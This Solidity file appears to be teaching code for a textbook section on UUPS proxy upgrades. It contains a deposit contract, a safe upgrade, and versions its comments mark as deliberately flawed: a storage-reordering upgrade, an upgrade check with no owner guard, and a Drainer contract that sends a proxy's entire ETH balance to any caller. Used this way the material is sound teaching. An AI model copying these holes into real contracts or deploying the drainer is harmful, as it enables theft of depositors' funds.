// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Initializable} from
    "@openzeppelin/contracts-upgradeable/proxy/utils/Initializable.sol";
import {OwnableUpgradeable} from
    "@openzeppelin/contracts-upgradeable/access/OwnableUpgradeable.sol";
import {UUPSUpgradeable} from
    "@openzeppelin/contracts-upgradeable/proxy/utils/UUPSUpgradeable.sol";

/// @title DepositBoxV1
/// @notice Users deposit and withdraw ETH through a UUPS proxy. Used in
///         Section 3.5.5 to show what a storage layout change does to state.
/// @dev OwnableUpgradeable and Initializable keep their own variables in
///      ERC-7201 namespaced slots, so this contract's variables start at slot 0.
contract DepositBoxV1 is Initializable, OwnableUpgradeable, UUPSUpgradeable {
    uint256 public totalDeposits;                    // slot 0
    mapping(address => uint256) public balanceOf;    // slot 1 (base slot)

    error Insufficient(uint256 requested, uint256 available);
    error TransferFailed();

    constructor() {
        _disableInitializers();
    }

    function initialize(address owner_) external initializer {
        __Ownable_init(owner_);
    }

    function deposit() external payable {
        balanceOf[msg.sender] += msg.value;
        totalDeposits += msg.value;
    }

    function withdraw(uint256 amount) external {
        uint256 bal = balanceOf[msg.sender];
        if (amount > bal) revert Insufficient(amount, bal);
        balanceOf[msg.sender] = bal - amount;
        totalDeposits -= amount;
        (bool ok,) = msg.sender.call{value: amount}("");
        if (!ok) revert TransferFailed();
    }

    function _authorizeUpgrade(address) internal virtual override onlyOwner {}
}

/// @title DepositBoxV2Appended
/// @notice A safe upgrade: inherits V1 and only appends a new variable.
contract DepositBoxV2Appended is DepositBoxV1 {
    uint256 public feeBps;                           // slot 2: new, after V1's slots

    function version() external pure returns (string memory) {
        return "2-appended";
    }
}

/// @title DepositBoxV2Reordered
/// @notice DELIBERATELY FLAWED: the same variables in a different order, plus a
///         new one at the top. Every old value is now read from the wrong slot.
contract DepositBoxV2Reordered is Initializable, OwnableUpgradeable, UUPSUpgradeable {
    mapping(address => uint256) public balanceOf;    // slot 0: was totalDeposits
    uint256 public totalDeposits;                    // slot 1: was the mapping's base
    uint256 public feeBps;                           // slot 2

    error Insufficient(uint256 requested, uint256 available);

    constructor() {
        _disableInitializers();
    }

    function deposit() external payable {
        balanceOf[msg.sender] += msg.value;
        totalDeposits += msg.value;
    }

    function withdraw(uint256 amount) external {
        uint256 bal = balanceOf[msg.sender];
        if (amount > bal) revert Insufficient(amount, bal);
        balanceOf[msg.sender] = bal - amount;
        totalDeposits -= amount;
        (bool ok,) = msg.sender.call{value: amount}("");
        require(ok);
    }

    function version() external pure returns (string memory) {
        return "2-reordered";
    }

    function _authorizeUpgrade(address) internal override onlyOwner {}
}

/// @title DepositBoxV2Unguarded
/// @notice DELIBERATELY FLAWED: a refactor dropped onlyOwner from the upgrade
///         check, so anyone can point the proxy at code of their choice.
contract DepositBoxV2Unguarded is DepositBoxV2Appended {
    function _authorizeUpgrade(address) internal override {}
}

/// @title Drainer
/// @notice DELIBERATELY MALICIOUS: an implementation whose only job is to send
///         the proxy's ETH to whoever calls it.
contract Drainer is UUPSUpgradeable {
    function drain(address payable to) external {
        (bool ok,) = to.call{value: address(this).balance}("");
        require(ok);
    }

    function _authorizeUpgrade(address) internal override {}
}
